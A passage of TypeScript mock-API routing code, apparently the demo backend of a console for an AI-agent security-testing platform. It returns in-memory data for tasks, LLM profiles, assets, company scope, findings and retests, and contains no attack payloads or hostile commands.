  if (path === "/auth/local" || (m === "POST" && (path === "/auth/login" || path === "/auth/init"))) return { token: "mock-demo" };
  if (m === "GET" && STATIC_GET[path]) return STATIC_GET[path]();
  if (path === "/settings" && m === "PUT") return { ...D.settings, ...b };
  if (path === "/gc" && m === "POST") return STATIC_GET["/gc"]();
  if (path === "/chat") return { reply: "(demo) I have injected this suggestion as a high-priority intent; the work agent will execute it as soon as possible.", mode: "hint" };
  if (path === "/workspace/list") return D.workspaceList(q.get("path") ?? "");
  if (path === "/workspace/read") return D.workspaceRead(q.get("path") ?? "");
  if (path === "/stats") return D.stats(task, { tasks: mockTasks, findings: mockFindings, activeTask: mockActiveTask });
  if (path === "/assets/counts") return mockAssetCounts(q.get("task_id"));
  if (path === "/traffic" && m === "DELETE") return { deleted: 0 };
  if (path === "/traffic/hosts" && m === "DELETE") return { deleted: (b.hosts as unknown[])?.length ?? 0 };
  if (path === "/llm/records" && m === "GET") return { records: mockLLMRecords, total: mockLLMRecords.length };
  if (path === "/llm/records" && m === "DELETE") return { deleted: 0 };
  if (path === "/llm" && m === "POST") return { ok: true };
  if (path === "/llm/test") return { ok: true, latency_ms: 128, model: String(b.model ?? "claude-opus-4-8"), reply: "OK" };
  if (path === "/llm/profiles" && m === "POST") return { id: Number(b.id) || 3 };
  if (path === "/llm/profiles/active") return { ok: true };
  if (path === "/llm/pool/reset") return { ...D.llmPool, chain: D.llmPool.chain.map((c) => ({ ...c, state: "ok", fails: 0, cooldown_secs: 0 })) };
  if (path.startsWith("/llm/oauth/") && m === "POST") return { error: "OAuth sign-in requires the ArtexV2 backend server (unavailable in mock preview mode)" };
  if (seg[0] === "llm" && seg[1] === "profiles" && seg.length === 3 && m === "DELETE") return { deleted: Number(seg[2]) };
  if (seg[0] === "llm" && seg[1] === "records" && seg.length === 3 && m === "GET") return D.llmRecordDetail(Number(seg[2]), mockLLMRecords);
  if (path === "/llm/records/tasks") {
    const c = new Map<string, number>();
    for (const r of mockLLMRecords) if (r.task_id) c.set(r.task_id, (c.get(r.task_id) ?? 0) + 1);
    return { tasks: [...c].map(([task_id, count]) => ({ task_id, count })) };
  }
  if (path === "/commands/stats" && m === "GET") {
    const t = new Map<string, { tool: string; total: number; errors: number }>();
    for (const c of D.commandRecords) { const k = c.tool || "-", s = t.get(k) ?? { tool: k, total: 0, errors: 0 }; s.total++; if (c.is_error) s.errors++; t.set(k, s); }
    return { stats: [...t.values()].sort((a, b) => b.total - a.total || a.tool.localeCompare(b.tool)) };
  }

  // Chat mentions
  if (path === "/chat/mentions" && m === "GET") {
    const kind = q.get("kind") ?? "", query = (q.get("q") ?? "").trim().toLowerCase(), off = Math.max(0, Number(q.get("cursor")) || 0);
    const items = [
      ...D.findings.map((f, i) => ({ kind: "finding", id: i + 1, label: f.name || f.vulnclass, description: `${f.severity} · ${f.summary}` })),
      ...D.companies.map((c) => ({ kind: "company", id: c.id, label: c.name, description: "company" })),
      ...D.assets.map((a) => ({ kind: a.type, id: a.id, label: a.type === "endpoint" ? `${a.method || "GET"} ${a.url}` : a.app_name || a.url || a.domain || a.ip || a.bundle_id || `Asset #${a.id}`, description: [a.type, a.page_title, a.service_name, a.bundle_id, a.ip].filter(Boolean).join(" · ") })),
    ].filter((i) => (!kind || kind === i.kind || (kind === "asset" && i.kind !== "finding" && i.kind !== "company")) && (!query || String(i.id) === query || `${i.label} ${i.description}`.toLowerCase().includes(query)))
     .sort((a, b) => Number(String(b.id) === query) - Number(String(a.id) === query) || b.id - a.id || a.kind.localeCompare(b.kind));
    return { items: items.slice(off, off + 20), next_cursor: off + 20 < items.length ? String(off + 20) : undefined };
  }

  // Task archives
  if (seg[0] === "task-archives") {
    if (seg.length === 1 && m === "GET") {
      const query = (q.get("q") ?? "").trim().toLowerCase(), state = (q.get("state") ?? "").trim();
      const filtered = mockTaskArchives.filter((a) => (!state || a.state === state) && (!query || [a.task_id, a.task_name, a.task_description].some((v) => String(v ?? "").toLowerCase().includes(query))));
      const p = paginate(filtered, q);
      return { ...p, items: p.items.map(publicArchive) };
    }
    if ((path === "/task-archives/restore/batch" || path === "/task-archives/delete/batch") && m === "POST") {
      const fn = path.includes("restore") ? mockRestoreArchive : mockDeleteArchive;
      return {
        items: bodyIDs(b.archive_ids).map(Number).map<ArchiveBatchItem>((id) => {
          const a = mockTaskArchives.find((i) => i.id === id);
          if (!a) return { id: String(id), archive_id: id, ok: false, queued: false, error: "archive not found" };
          try { fn(a); return { id: String(id), archive_id: id, ok: true, queued: true }; }
          catch (e) { return { id: String(id), archive_id: id, ok: false, queued: false, error: (e as Error).message }; }
        }),
      };
    }
    const a = mockTaskArchives.find((i) => i.id === Number(seg[1]));
    if (!a) throw new Error("archive not found");
    if (seg.length === 2 && m === "GET") return publicArchive(a);
    if (seg.length === 3 && seg[2] === "restore" && m === "POST") { mockRestoreArchive(a); return publicArchive(a); }
    if (seg.length === 2 && m === "DELETE") { mockDeleteArchive(a); return publicArchive(a); }
  }

  // Task categories & templates
  if (seg[0] === "task-categories") {
    if (seg.length === 1 && m === "GET") return { categories: mockTaskCategorySnapshot() };
    if (seg.length === 1 && m === "POST") {
      const name = normName(b.name);
      if (!name) throw new Error("category name cannot be empty");
      if (mockTaskCategories.some((c) => c.name.toLowerCase() === name.toLowerCase())) throw new Error("category name already exists");
      const now = nowISO(), cat: TaskCategory = { id: maxId(mockTaskCategories) + 1, name, task_count: 0, created_at: now, updated_at: now };
      mockTaskCategories.push(cat);
      return cat;
    }
    const cid = Number(seg[1]);
    if (seg.length === 2 && m === "PATCH") {
      const cat = mockTaskCategories.find((i) => i.id === cid);
      if (!cat) throw new Error("task category not found");
      const name = normName(b.name);
      if (!name) throw new Error("category name cannot be empty");
      if (mockTaskCategories.some((i) => i.id !== cid && i.name.toLowerCase() === name.toLowerCase())) throw new Error("category name already exists");
      cat.name = name; cat.updated_at = nowISO();
      for (const t of mockTasks) if (t.category_id === cid) t.category_name = name;
      return { ...cat, task_count: mockTasks.filter((t) => t.category_id === cid).length };
    }
    if (seg.length === 2 && m === "DELETE") {
      const idx = mockTaskCategories.findIndex((i) => i.id === cid);
      if (idx < 0) throw new Error("task category not found");
      mockTaskCategories.splice(idx, 1);
      for (const t of mockTasks) if (t.category_id === cid) { t.category_id = undefined; t.category_name = undefined; }
      return { deleted: cid };
    }
  }
  if (seg[0] === "task-templates") {
    if (seg.length === 1 && m === "GET") return { templates: mockTaskTemplates };
    if (seg.length === 1 && m === "POST") {
      const name = normName(b.name), description = String(b.description ?? "").trim(), goal = String(b.goal ?? "").trim(), now = nowISO();
      if (!name || !description || !goal) throw new Error("fill in the template name, description and goal");
      if (mockTaskTemplates.some((t) => normName(t.name).toLowerCase() === name.toLowerCase())) throw new Error("template name already exists");
      const created: TaskTemplate = { id: maxId(mockTaskTemplates) + 1, name, description, goal, created_at: now, updated_at: now };
      mockTaskTemplates.unshift(created);
      return created;
    }
    const id = Number(seg[1]);
    if (seg.length === 2 && m === "PATCH") {
      const tpl = mockTaskTemplates.find((i) => i.id === id);
      if (!tpl) return {};
      const name = typeof b.name === "string" ? normName(b.name) : tpl.name;
      const description = typeof b.description === "string" ? b.description.trim() : tpl.description;
      const goal = typeof b.goal === "string" ? b.goal.trim() : tpl.goal;
      if (!name || !description || !goal) throw new Error("fill in the template name, description and goal");
      if (mockTaskTemplates.some((i) => i.id !== id && normName(i.name).toLowerCase() === name.toLowerCase())) throw new Error("template name already exists");
      Object.assign(tpl, { name, description, goal, updated_at: nowISO() });
      mockTaskTemplates.sort((a, b) => b.updated_at.localeCompare(a.updated_at) || b.id - a.id);
      return tpl;
    }
    if (seg.length === 2 && m === "DELETE") { const idx = mockTaskTemplates.findIndex((i) => i.id === id); if (idx >= 0) mockTaskTemplates.splice(idx, 1); return { deleted: id }; }
  }

  // Tasks
  if (path === "/active") {
    const id = String(b.id ?? mockActiveTask);
    if (mockTasks.some((i) => i.id === id)) { mockActiveTask = id; for (const t of mockTasks) t.active = t.id === id; }
    return { active: mockActiveTask };
  }
  if (seg[0] === "tasks") {
    if (seg.length === 1 && m === "GET") { sortMockTasks(); return { tasks: mockTasks.map(publicMockTask), active: mockActiveTask }; }
    if (seg.length === 1 && m === "POST") {
      let sfx = 1; while (mockTasks.some((i) => i.id === `t-new-${sfx}`)) sfx++;
      const id = `t-new-${sfx}`, now = new Date(), pids = [...((b.llm_profile_ids as number[] | undefined) ?? [])];
      const cids = [...new Set((b.company_ids as number[] | undefined) ?? [])];
      if (cids.some((cid) => !mockCompanies.some((c) => c.id === cid))) throw new Error("linked company not found or invalid");
      const catId = typeof b.category_id === "number" ? b.category_id : undefined;
      const cat = catId === undefined ? undefined : mockTaskCategories.find((i) => i.id === catId);
      if (catId !== undefined && !cat) throw new Error("task category not found");
      const created: Task = {
        id, name: String(b.name ?? ""), category_id: cat?.id, category_name: cat?.name, description: String(b.description ?? "New task"), goal: String(b.goal ?? ""),
        status: "created", created_at: now.toISOString(), created_unix: Math.floor(now.getTime() / 1000), paused: false, active: true, in_flight: 0,
        findings: { critical: 0, high: 0, medium: 0, low: 0 }, stalled: false, goals_total: 0, goals_met: 0, engine_mode: "idle",
        tokens: { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 },
        llm_profile_id: pids[0], llm_profile_ids: pids, llm_rotate: b.llm_rotate === true, active_llm_profile_id: pids[0],
        llm_failover_state: pids.length ? "ready" : "default", source_task_ids: [...((b.source_task_ids as string[] | undefined) ?? [])], company_ids: cids,
      };
      const ntid = nextMockTaskAssetID++; mockTaskAssetIDs.set(id, ntid);
      const selCo = new Set(cids);
      for (const a of mockAssets) {
        if (a.company_id === undefined || !selCo.has(a.company_id)) continue;
        if (!a.task_ids.includes(ntid)) a.task_ids.push(ntid);
        const co = mockCompanies.find((c) => c.id === a.company_id);
        setMockTaskAssetSource(id, a.id, { task_source: "company", task_source_summary: `Company linked at task creation: ${co?.name ?? `#${a.company_id}`}`, task_source_node_id: undefined });
      }
      for (const t of mockTasks) t.active = false;
      mockTasks.unshift(created); mockActiveTask = id;
      return created;
    }
    if (path === "/tasks/archive/batch" && m === "POST") {
      const req = bodyIDs(b.task_ids), sel = new Set(req), ordered: string[] = [], visiting = new Set<string>(), visited = new Set<string>();
      const visit = (id: string) => {
        if (visited.has(id) || visiting.has(id)) return;
        visiting.add(id);
        for (const c of mockTasks) if (sel.has(c.id) && (c.source_task_ids ?? []).map(String).includes(id)) visit(c.id);
        visiting.delete(id); visited.add(id); ordered.push(id);
      };
      for (const id of req) visit(id);
      const byID = new Map<string, ArchiveBatchItem>();
      for (const id of ordered) {
        try { const a = mockArchiveTask(id); byID.set(id, { id, archive_id: a.id, ok: true, queued: true }); }
        catch (e) { byID.set(id, { id, ok: false, queued: false, error: (e as Error).message }); }
      }
      return { items: req.map((id) => byID.get(id) ?? { id, ok: false, queued: false, error: "task not found" }) };
    }
    if (path === "/tasks/control/batch" && m === "POST") return { items: bodyIDs(b.task_ids).map((id) => controlMockTask(id, b.action === "resume" ? "resume" : "pause")) };
    if (path === "/tasks/category/batch" && m === "POST") {
      const tids = [...new Set(Array.isArray(b.task_ids) ? b.task_ids.map(String) : [])];
      if (!tids.length || tids.length > 100) throw new Error("task_ids must contain 1-100 items");
      const cid = typeof b.category_id === "number" ? b.category_id : undefined;
      const cat = cid === undefined ? undefined : mockTaskCategories.find((i) => i.id === cid);
      if (cid !== undefined && !cat) throw new Error("task category not found");
      return {
        items: tids.map((id) => { const t = mockTasks.find((i) => i.id === id); if (!t) return { id, ok: false, error: "task not found" }; t.category_id = cat?.id; t.category_name = cat?.name; return { id, ok: true }; }),
        category: cat ? mockTaskCategorySnapshot().find((i) => i.id === cat.id) : null,
      };
    }
    const tid = seg[1];
    if (seg.length === 2) {
      if (m === "GET") { const t = mockTasks.find((i) => i.id === tid); if (!t) throw new Error("task not found"); return publicMockTask(t); }
      if (m === "PATCH") {
        const t = mockTasks.find((i) => i.id === tid);
        if (!t) throw new Error("task not found");
        if (typeof b.name === "string") t.name = b.name.trim();
        if (typeof b.pinned === "boolean") { t.pinned = b.pinned; t.pinned_at = b.pinned ? (t.pinned_at ?? nowISO()) : null; }
        sortMockTasks();
        return structuredClone(t);
      }
      if (m === "DELETE") {
        const ntid = mockTaskAssetID(tid), idx = mockTasks.findIndex((i) => i.id === tid);
        if (idx >= 0) mockTasks.splice(idx, 1);
        mockTaskAssetIDs.delete(tid); deleteMockTaskAssetSources(tid);
        if (ntid !== undefined) for (const a of mockAssets) a.task_ids = a.task_ids.filter((x) => x !== ntid);
        let findingsDeleted = 0, llmRecordsDeleted = 0;
        if (b.delete_findings) { for (let i = mockFindings.length - 1; i >= 0; i--) if (mockFindings[i].task_id === tid) { mockFindings.splice(i, 1); findingsDeleted++; } }
        else for (const f of mockFindings) if (f.task_id === tid) { f.task_id = undefined; f.task_description = ""; }
        if (b.delete_llm_records) for (let i = mockLLMRecords.length - 1; i >= 0; i--) if (mockLLMRecords[i].task_id === tid) { mockLLMRecords.splice(i, 1); llmRecordsDeleted++; }
        if (mockActiveTask === tid) { mockActiveTask = mockTasks[0]?.id ?? ""; for (const t of mockTasks) t.active = t.id === mockActiveTask; }
        return { deleted: tid, assets_deleted: b.delete_assets ? 1 : 0, assets_detached: 0, traffic_deleted: b.delete_traffic ? 1 : 0, files_deleted: Boolean(b.delete_files), findings_deleted: findingsDeleted, llm_records_deleted: llmRecordsDeleted };
      }
    }
    if (seg[2] === "archive" && seg.length === 3 && m === "POST") return publicArchive(mockArchiveTask(tid));
    if (seg[2] === "category" && seg.length === 3 && m === "PATCH") {
      const t = mockTasks.find((i) => i.id === tid); if (!t) throw new Error("task not found");
      const cid = typeof b.category_id === "number" ? b.category_id : undefined;
      const cat = cid === undefined ? undefined : mockTaskCategories.find((i) => i.id === cid);
      if (cid !== undefined && !cat) throw new Error("task category not found");
      t.category_id = cat?.id; t.category_name = cat?.name;
      return t;
    }
    if (seg[2] === "llm" && seg.length === 3 && m === "PUT") {
      const ids = [...((b.llm_profile_ids as number[] | undefined) ?? [])], activeID = typeof b.active_llm_profile_id === "number" ? b.active_llm_profile_id : ids[0];
      const t = mockTasks.find((i) => i.id === tid);
      if (t) Object.assign(t, { llm_profile_ids: ids, ...(typeof b.llm_rotate === "boolean" ? { llm_rotate: b.llm_rotate } : {}), llm_profile_id: ids[0], active_llm_profile_id: activeID, llm_failover_state: ids.length ? "ready" : "default", llm_failover_reason: undefined });
      return { id: tid, llm_profile_ids: ids, active_llm_profile_id: activeID, llm_failover_state: ids.length ? "ready" : "default", reopened_intents: 0 };
    }
    if (seg[2] === "llm" && seg[3] === "resolution" && m === "GET") {
      const t = mockTasks.find((i) => i.id === tid); if (!t) throw new Error("task not found");
      return { mainagent: mockRoleResolution(t, "mainagent"), planner: mockRoleResolution(t, "planner"), worker: mockRoleResolution(t, "worker") };
    }
    if (seg[2] === "intents" && seg[4] === "control" && m === "POST") {
      const iid = seg[3], numId = Number(iid.replace(/\D/g, "")) || 0;
      if (b.action === "cancel") {
        const idx = mockIntents.findIndex((i) => i.id === iid), it = mockIntents[idx];
        if (!it || it.inherited || !["running", "paused", "open"].includes(it.state)) throw new Error("Worker state has changed");
        if (b.mode === "hard") { mockIntents.splice(idx, 1); return { id: numId, state: "", deleted: { intents: 1, facts: 1, findings: 1, activities: mockActivity.filter((i) => i.intent_id === iid).length } }; }
        it.state = "deleted"; it.delete_reason = String(b.reason ?? "");
        return { id: numId, state: "deleted" };
      }
      const res = controlMockIntent(iid, b.action === "resume" ? "resume" : "pause");
      if (!res.ok) throw new Error(res.error ?? "Worker state has changed");
      return { id: numId, state: res.state };
    }
    if (seg[2] === "intents" && seg[4] === "messages" && m === "POST") {
      const iid = seg[3], res = sendMockWorkerMessage(iid, String(b.message ?? ""), String(b.request_id ?? ""));
      if (!res.ok) throw new Error(res.error ?? "Worker state has changed");
      return { id: Number(iid.replace(/\D/g, "")) || 0, state: res.state ?? "running", accepted: true, request_id: res.requestId ?? "" };
    }
    if (seg[2] === "control" && seg.length === 3 && m === "POST") {
      const res = controlMockTask(tid, b.action === "resume" ? "resume" : "pause");
      if (!res.ok) throw new Error(res.error ?? "task state has changed");
      const t = mockTasks.find((i) => i.id === tid);
      return { id: tid, paused: Boolean(t?.paused), queued: Boolean(t?.queued), status: t?.status ?? "" };
    }
    if (seg[2] === "chat" && seg[3] === "status") return { running: false };
    if (seg[2] === "chat" && seg[3] === "stop") return { status: "stopped" };
    if (seg[2] === "coverage" && seg.length === 3) return D.coverage;
    if (seg[2] === "coverage-graph") return D.coverageGraph;
    if (seg[2] === "asset-refs") return D.assetRefsFor(Number(q.get("asset_id") ?? 0));
    if (seg[2] === "scope") {
      if (seg.length === 3 && m === "GET") return { scope: mockTaskScopes.get(tid) ?? [] };
      if (seg.length === 3 && m === "POST") {
        const kind = String(b.kind ?? "") as TaskScopeRow["kind"], val = String(b.value ?? "").trim();
        const row: TaskScopeRow = { id: Date.now(), task_id: mockTaskAssetID(tid) ?? Number(tid), kind, source: "manual", ...(kind === "root_domain" || kind === "subdomain" ? { domain: val } : kind === "ip" || kind === "cidr" ? { net: val } : { value: val }) };
        mockTaskScopes.set(tid, [...(mockTaskScopes.get(tid) ?? []), row]);
        return row;
      }
      if (seg.length === 4 && m === "DELETE") { mockTaskScopes.set(tid, (mockTaskScopes.get(tid) ?? []).filter((r) => r.id !== Number(seg[3]))); return { ok: true }; }
    }
    if (seg[2] === "assets") {
      const ntid = mockTaskAssetID(tid);
      if (seg.length === 3 && m === "POST") {
        if (!mockTasks.some((i) => i.id === tid) || ntid === undefined) throw new Error("task not found");
        if (Array.isArray(b.scope)) {
          if (!b.scope.length) throw new Error("fill in a valid test scope");
          const rules: CompanyScopeRule[] = b.scope.map((cand, idx) => {
            if (typeof cand === "string") { const iss = classifyCompanyScopeLine(cand, idx + 1); if (!iss.rule || iss.error) throw new Error(`Scope entry ${idx + 1} is invalid: ${iss.error ?? "unrecognized"}`); return iss.rule; }
            const it = cand as { kind?: unknown; value?: unknown }, val = String(it?.value ?? "").trim();
            const rule = it?.kind && isCompanyScopeKind(it.kind) ? { kind: it.kind, value: val } : classifyCompanyScopeLine(val, idx + 1).rule;
            const err = rule ? companyScopeRuleError(rule) : "unrecognized";
            if (!rule || err) throw new Error(`Scope entry ${idx + 1} is invalid: ${err}`);
            return rule;
          });
          const mut: TaskAssetScopeMutation = { requested: rules.length, assets_linked: 0, assets_existing: 0, scopes_added: 0, scopes_existing: 0 };
          const curScopes = mockTaskScopes.get(tid) ?? [];
          const skeys = new Set(curScopes.map((r) => `${r.kind}|${r.domain ?? r.net ?? r.value ?? r.company_id ?? ""}`));
          for (const rule of rules) {
            const norm = normalizeCompanyScopeValue(rule);
            const sc: TaskScopeRow = { id: Date.now() + curScopes.length, task_id: ntid, kind: rule.kind === "domain" ? "root_domain" : rule.kind, source: "manual", reason: "manually added by the user on the test assets page", ...(rule.kind === "domain" ? { domain: norm } : rule.kind === "ip" ? { net: `${norm}/${norm.includes(":") ? 128 : 32}` } : rule.kind === "cidr" ? { net: norm } : { value: norm }) };
            const sk = `${sc.kind}|${sc.domain ?? sc.net ?? sc.value ?? ""}`;
            if (skeys.has(sk)) mut.scopes_existing++; else { skeys.add(sk); curScopes.push(sc); mut.scopes_added++; }
            if (rule.kind !== "domain" && rule.kind !== "ip") continue;
            const type = rule.kind === "domain" ? "root_domain" : "ip";
            let asset = mockAssets.find((i) => i.type === type && (type === "root_domain" ? i.domain : i.ip) === norm);
            const had = asset?.task_ids.includes(ntid) ?? false;
            if (!asset) { asset = { id: maxId(mockAssets) + 1, type, task_ids: [], ...(type === "root_domain" ? { domain: norm, root_domain: norm } : { ip: norm }), last_seen: nowISO() }; mockAssets.push(asset); }
            if (had) mut.assets_existing++; else { asset.task_ids.push(ntid); mut.assets_linked++; }
            setMockTaskAssetSource(tid, asset.id, { task_source: "manual", task_source_summary: "manually added by the user on the test assets page", task_source_node_id: undefined });
          }
          mockTaskScopes.set(tid, curScopes);
          return mut;
        }
        const ids = [...new Set(Array.isArray(b.asset_ids) ? b.asset_ids.map(Number) : [])], sum = String(b.source_summary ?? "").trim();
        if (!ids.length || ids.length > 100 || !sum) throw new Error("select assets and fill in the source note");
        const reqAssets = ids.map((id) => mockAssets.find((a) => a.id === id));
        if (reqAssets.some((a) => !a)) throw new Error("asset not found");
        const mut: TaskAssetMutation = { requested: ids.length, attached: 0, existing: 0 };
        for (const a of reqAssets) {
          if (!a) continue;
          if (a.task_ids.includes(ntid)) mut.existing++; else { a.task_ids.push(ntid); mut.attached++; }
          setMockTaskAssetSource(tid, a.id, { task_source: "manual", task_source_summary: sum, task_source_node_id: undefined });
        }
        return mut;
      }
      if (seg.length === 4 && m === "DELETE") {
        const asset = mockAssets.find((i) => i.id === Number(seg[3]));
        if (ntid === undefined || !asset) throw new Error("task or asset not found");
        if (!asset.task_ids.includes(ntid)) throw new Error("asset is not linked to the current task");
        asset.task_ids = asset.task_ids.filter((id) => id !== ntid);
        deleteMockTaskAssetSources(tid, asset.id);
        return { detached: asset.id };
      }
    }
    if (seg[2] === "intent-assets" && seg.length === 3 && m === "GET") {
      const maps = tid === "t-acme-web" ? [{ intentID: "i3", assetID: 6, summary: "The admin feature enumeration intent was selected from the preceding subdomain finding" }, { intentID: "i5", assetID: 3, summary: "The order API testing intent was selected from the API task goal" }] : tid === "t-acme-api" ? [{ intentID: "i5", assetID: 3, summary: "The order API testing intent was selected from the API task goal" }] : [];
      const srcTid = mockTaskAssetID(tid) ?? 0;
      const assets: IntentAsset[] = maps.flatMap((mp) => {
        const st = mockAssets.find((i) => i.id === mp.assetID); if (!st) return [];
        const a = mockAssetForTask(tid, st);
        return [{ intent_id: mp.intentID, asset_id: a.id, type: a.type, label: a.domain ?? a.ip ?? a.app_name ?? a.url ?? a.service_name ?? `#${a.id}`, source: a.task_source ?? "agent", source_summary: a.task_source_summary ?? mp.summary, source_node_id: a.task_source_node_id, source_task_id: srcTid, inherited: false }];
      });
      return { assets };
    }
  }

  // Assets & Companies
  if (path === "/assets" && m === "GET") {
    const type = q.get("type") ?? "", taskID = q.get("task_id"), ntid = taskID ? mockTaskAssetID(taskID) : undefined, dsl = q.get("dsl") ?? "";
    const list = mockAssets.filter((a) => (!type || a.type === type) && (!taskID || (ntid !== undefined && a.task_ids.includes(ntid))) && (!dsl || mockAssetMatchesDSL(a, dsl)));
    const lim = Number(q.get("limit") ?? 50), off = Number(q.get("offset") ?? 0);
    const page = list.slice(off, off + lim).map((a) => (taskID ? mockAssetForTask(taskID, a) : a));
    return { count: page.length, total: list.length, assets: page };
  }
  if (path === "/assets" && m === "DELETE") {
    const ids = new Set(Array.isArray(b.ids) ? b.ids.map(Number) : []); let deleted = 0;
    for (let i = mockAssets.length - 1; i >= 0; i--) if (ids.has(mockAssets[i].id)) { mockAssets.splice(i, 1); deleted++; }
    return { deleted };
  }
  if (seg[0] === "companies") {
    if (seg.length === 1 && m === "GET") return structuredClone(mockCompanies);
    if (seg.length === 1 && m === "POST") {
      const name = String(b.name ?? "").trim();
      if (!name) throw new Error("company name cannot be empty");
      if (mockCompanies.some((c) => c.name.toLowerCase() === name.toLowerCase())) throw new Error("company already exists");
      const id = maxId(mockCompanies) + 1, sr = mockScopeRows(id, b.scope);
      mockCompanies.push({ id, name, asset_count: 0, scope: sr.rows } satisfies Company);
      return { id, created: true, scope_added: sr.rows.length, scope_skipped: sr.skipped, scope_invalid: sr.invalid };
    }
    const id = Number(seg[1]);
    if (seg[2] === "scope" && m === "POST") {
      const co = mockCompanies.find((i) => i.id === id); if (!co) throw new Error("company not found");
      const reset = b.reset === true, sr = mockScopeRows(id, b.scope, reset ? [] : (co.scope ?? []));
      if (reset && sr.invalid > 0) throw new Error("company scope contains invalid rules; the original scope was not overwritten");
      co.scope = reset ? sr.rows : [...(co.scope ?? []), ...sr.rows];
      return { added: sr.rows.length, skipped: sr.skipped, invalid: sr.invalid };
    }
    if (seg.length === 2 && m === "DELETE") {
      const idx = mockCompanies.findIndex((i) => i.id === id); if (idx < 0) throw new Error("company not found");
      mockCompanies.splice(idx, 1); let assets_deleted = 0;
      for (let i = mockAssets.length - 1; i >= 0; i--) if (mockAssets[i].company_id === id) { if (b.delete_assets === true) { mockAssets.splice(i, 1); assets_deleted++; } else delete mockAssets[i].company_id; }
      return { deleted: 1, assets_deleted };
    }
  }

  // Exploration (findings, intents, tokens, nodes, activity)
  if (seg[0] === "exploration") {
    if (seg[1] === "findings") {
      if (path === "/exploration/findings/stats") {
        const tm = new Map<string, { name: string; description: string; count: number }>();
        for (const f of mockFindings) {
          if (!f.task_id) continue;
          const cur = tm.get(f.task_id) ?? { name: mockTasks.find((c) => c.id === f.task_id)?.name ?? "", description: f.task_description ?? "", count: 0 };
          cur.count++; tm.set(f.task_id, cur);
        }
        return {
          total: mockFindings.length, pending: mockFindings.filter((f) => f.status === "pending").length,
          submitted: mockFindings.filter((f) => (f.report_state ?? "none") === "submitted").length,
          accepted: mockFindings.filter((f) => f.report_state === "accepted").length,
          critical: mockFindings.filter((f) => f.severity === "critical").length, high: mockFindings.filter((f) => f.severity === "high").length,
          medium: mockFindings.filter((f) => f.severity === "medium").length, low: mockFindings.filter((f) => f.severity === "low").length,
          vulnclasses: [...new Set(mockFindings.map((f) => f.vulnclass))].sort(),
          tasks: [...tm].map(([id, v]) => ({ id, ...v })),
        };
      }
      if (path === "/exploration/findings/bulk-report-state" && m === "POST") {
        const ids = Array.isArray(b.ids) ? b.ids : [], state = typeof b.report_state === "string" ? b.report_state : "";
        let updated = 0, missing = 0;
        const results = ids.map((id) => {
          const f = mockFindings.find((i) => i.id === String(id));
          if (!f) { missing++; return { id, found: false, changed: false }; }
          const from = f.report_state ?? "none", changed = from !== state;
          if (changed) { f.report_state = state as typeof f.report_state; updated++; }
          return { id, found: true, changed, from };
        });
        return { updated, missing, results };
      }
      if (path === "/exploration/findings/asset-tree") { const list = mockFilterFindings(q); return { nodes: mockBuildAssetTree(list), finding_total: list.length, truncated: false }; }
      if (path === "/exploration/findings/groups") {
        const list = mockApplyAssetScope(mockFilterFindings(q), q.get("asset_scope"));
        const grouped = new Map<string, typeof list>();
        for (const f of list) { const k = f.task_id ?? "__unassigned__"; grouped.set(k, [...(grouped.get(k) ?? []), f]); }
        const groups = [...grouped].map(([k, items]) => {
          const o = mockTasks.find((c) => c.id === k);
          return {
            task_id: k === "__unassigned__" ? null : k, task_name: o?.name ?? "", task_description: o?.description ?? items[0]?.task_description ?? "", task_status: o?.status ?? "",
            count: items.length, critical: items.filter((f) => f.severity === "critical").length, high: items.filter((f) => f.severity === "high").length,
            medium: items.filter((f) => f.severity === "medium").length, low: items.filter((f) => f.severity === "low").length,
            last_found_at: items.reduce((l, f) => (f.ts > l ? f.ts : l), ""), max_severity: Math.max(...items.map((f) => SEV_ORD[f.severity])),
          };
        }).sort((l, r) => q.get("sort") === "severity" ? r.max_severity - l.max_severity || r.last_found_at.localeCompare(l.last_found_at) : r.last_found_at.localeCompare(l.last_found_at));
        const p = paginate(groups, q, 10, 100, "limit");
        return { items: p.items, total: p.total, finding_total: list.length, page: p.page, page_size: p.size };
      }
      if (path === "/exploration/findings/retests/active" && m === "GET") {
        return { retests: mockRetests.filter((i) => ["pending", "running"].includes(i.status) && i.conversation_id != null).map((i) => ({ id: i.id, finding_id: D.findings[i.finding_id - 1].id, conversation_id: i.conversation_id, status: i.status })) };
      }
      if (seg[3] === "retests") {
        const f = mockFindings.find((i) => i.id === seg[2]); if (!f) throw new Error("finding not found");
        const fid = D.findings.findIndex((i) => i.id === f.id) + 1;
        if (m === "GET") return { retests: structuredClone(mockRetests.filter((i) => i.finding_id === fid)) };
        if (m === "POST") {
          const ex = mockRetests.find((i) => i.finding_id === fid && ["pending", "running"].includes(i.status));
          if (ex) return { retest: structuredClone(ex), created: false };
          const now = nowISO(), cid = maxId(mockConversations) + 1;
          mockConversations.unshift({ id: cid, agent_key: "retester", title: `Retest #${f.id} · ${f.name || f.vulnclass}`, pinned: false, created_at: now, updated_at: now });
          const rt: FindingRetest = { id: mockRetests.length + 1, finding_id: fid, conversation_id: cid, status: "running", verdict: "", notes: String(b.notes ?? ""), summary: "", evidence: "", error: "", created_at: now, started_at: now, finished_at: null };
          mockRetests.unshift(rt);
          mockRetestMessages[cid] = [
            { seq: 1, worker: "retester", ts: now, kind: "user", summary: `Please retest finding #${f.id}`, detail: rt.notes },
            { seq: 2, worker: "retester", ts: now, kind: "text", summary: "Demo retest in progress (no requests sent to the target)", detail: "Demo retest in progress (no requests sent to the target)" },
          ];
          return { retest: structuredClone(rt), created: true };
        }
      }
      if (seg[3] === "deepen" && m === "POST") {
        const f = mockFindings.find((c) => c.id === seg[2]), desc = String(b.description ?? "").trim();
        if (!desc) throw new Error("description is required");
        if ([...desc].length > 4000) throw new Error("description must be at most 4000 characters");
        if (!f) throw new Error("finding not found");
        if (!f.task_id || !mockTasks.some((c) => c.id === f.task_id)) throw new Error("finding origin task or node is no longer available");
        return { task_id: f.task_id, intent_id: `mock-deepen-${Date.now()}`, state: "open", queued: false };
      }
      if (seg[3] === "traffic") {
        const fid = seg[2];
        if (!mockFindings.some((i) => i.id === fid)) throw new Error("finding not found");
        const bindings = mockTrafficBindings(fid);
        const bump = () => { mockFindingTrafficVersion[fid] = (mockFindingTrafficVersion[fid] ?? 1) + 1; };
        if (seg.length === 5 && seg[4] !== "order" && m === "GET") {
          const bd = bindings.find((i) => i.id === seg[4]); if (!bd) throw new Error("evidence not found");
          const body = mockEvidenceBodies[bd.snapshot.source_traffic_id] ?? { req: "", resp: "" };
